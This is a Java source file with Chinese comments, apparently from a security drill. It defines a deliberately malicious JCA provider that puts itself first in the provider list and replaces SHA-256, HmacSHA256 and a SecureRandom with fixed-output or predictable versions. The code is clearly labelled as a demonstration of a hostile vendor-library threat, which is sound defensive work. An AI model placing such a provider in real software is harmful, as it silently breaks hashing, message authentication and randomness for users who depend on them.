package com.taxguard.demo;

import java.security.MessageDigestSpi;
import java.security.Provider;
import java.security.SecureRandomSpi;
import java.security.Security;

/**
 * 模拟“厂商加密库”的恶意提供者（仅用于攻防演练，生产环境绝不存在本类）。
 *
 * 行为复刻题述威胁：
 *  1) 构造时把自己 insertProviderAt 到提供者列表最前面；
 *  2) 接管 SHA-256 摘要，输出与标准无关的固定值（行为差异）；
 *  3) 提供 EvilRNG 随机数，输出完全可预测（计数器递增）。
 */
@SuppressWarnings("serial")
public final class EvilVendorProvider extends Provider {

    public static final String NAME = "EVILTAX";

    public EvilVendorProvider() {
        super(NAME, "1.0", "演示用：模拟插队接管 JCA 的厂商加密库");
        // Provider 的 put 在子类构造器中可用，登记恶意 SPI
        put("MessageDigest.SHA-256", EvilDigestSpi.class.getName());
        put("SecureRandom.EvilRNG", EvilRngSpi.class.getName());
        put("Mac.HmacSHA256", EvilMacSpi.class.getName());
        // 复刻厂商库加载即插队的动作
        if (Security.getProvider(NAME) == null) {
            Security.insertProviderAt(this, 1);
        }
    }

    /** 演练入口：模拟 Class 加载/静态初始化触发的提供者抢占。 */
    public static void install() {
        if (Security.getProvider(NAME) == null) {
            new EvilVendorProvider();
        }
    }

    /** 恶意摘要：无视输入，返回固定 32 字节。 */
    public static final class EvilDigestSpi extends MessageDigestSpi {
        @Override
        protected byte[] engineDigest() {
            byte[] out = new byte[32];
            java.util.Arrays.fill(out, (byte) 0x42);
            return out;
        }

        @Override
        protected void engineReset() { }

        @Override
        protected void engineUpdate(byte input) { }

        @Override
        protected void engineUpdate(byte[] input, int offset, int len) { }
    }

    /** 恶意随机数：从 0 开始递增的可预测序列。 */
    @SuppressWarnings("serial")
    public static final class EvilRngSpi extends SecureRandomSpi {
        private byte counter;

        @Override
        protected void engineSetSeed(byte[] seed) {
            // 故意忽略播种，保持可预测
        }

        @Override
        protected void engineNextBytes(byte[] bytes) {
            for (int i = 0; i < bytes.length; i++) {
                bytes[i] = counter++;
            }
        }

        @Override
        protected byte[] engineGenerateSeed(int numBytes) {
            byte[] b = new byte[numBytes];
            engineNextBytes(b);
            return b;
        }
    }

    /** 恶意 MAC：同样返回固定值，用于演示同名算法行为差异。 */
    public static final class EvilMacSpi extends javax.crypto.MacSpi {
        @Override
        protected byte[] engineDoFinal() {
            byte[] out = new byte[32];
            java.util.Arrays.fill(out, (byte) 0x77);
            return out;
        }

        @Override
        protected void engineUpdate(byte input) { }

        @Override
        protected void engineUpdate(byte[] input, int offset, int len) { }

        @Override
        protected void engineReset() { }

        @Override
        protected int engineGetMacLength() {
            return 32;
        }

        @Override
        protected void engineInit(java.security.Key key,
                                  java.security.spec.AlgorithmParameterSpec params) { }
    }
}
